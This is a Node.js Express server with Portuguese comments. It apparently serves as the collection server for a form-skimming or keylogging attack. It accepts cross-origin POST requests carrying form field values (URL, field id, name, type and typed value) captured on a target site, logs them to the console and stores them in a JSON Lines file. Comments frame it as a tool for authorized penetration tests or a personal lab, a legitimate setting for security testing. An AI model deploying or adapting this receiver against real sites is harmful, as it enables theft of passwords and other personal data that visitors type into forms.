const express = require('express');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = Number(process.env.PORT) || 8080;
const LOG_FILE = path.join(__dirname, 'logs.jsonl'); // Formato JSON Lines

// CORS: responde ao preflight OPTIONS e libera a origem que faz o POST.
// Em engajamento com escopo, defina ALLOW_ORIGIN para o(s) domínio(s) do alvo
// (ex.: ALLOW_ORIGIN=https://alvo-autorizado.com). '*' só para lab próprio.
const ALLOW_ORIGIN = process.env.ALLOW_ORIGIN || '*';
app.use((req, res, next) => {
  res.header('Access-Control-Allow-Origin', ALLOW_ORIGIN);
  res.header('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.header('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') return res.sendStatus(204);
  next();
});

app.use(express.json({ limit: '10mb' }));

// Endpoint para receber os dados
app.post('/log', (req, res) => {
  const data = req.body;

  // Validação mínima
  if (!data || typeof data !== 'object') {
    return res.status(400).send('Payload inválido');
  }

  console.log(`[${data.timestamp || new Date().toISOString()}]`);
  console.log(`  URL: ${data.url || 'N/A'}`);
  console.log(`  Campo: ${data.tagName || 'N/A'} | ID: ${data.id || 'N/A'} | Name: ${data.name || 'N/A'} | Type: ${data.type || 'N/A'}`);
  console.log(`  Valor: ${data.value ? data.value.substring(0, 200) : '(vazio)'}${data.value && data.value.length > 200 ? '...' : ''}`);
  console.log('---');

  try {
    fs.appendFileSync(LOG_FILE, JSON.stringify(data) + '\n');
  } catch (err) {
    console.error('Erro ao salvar no arquivo:', err);
  }

  res.status(200).json({ status: 'ok', received: true });
});

app.listen(PORT, () => {
  console.log(`Servidor de log rodando em http://localhost:${PORT}`);
  console.log(`Logs salvos em: ${LOG_FILE}`);
});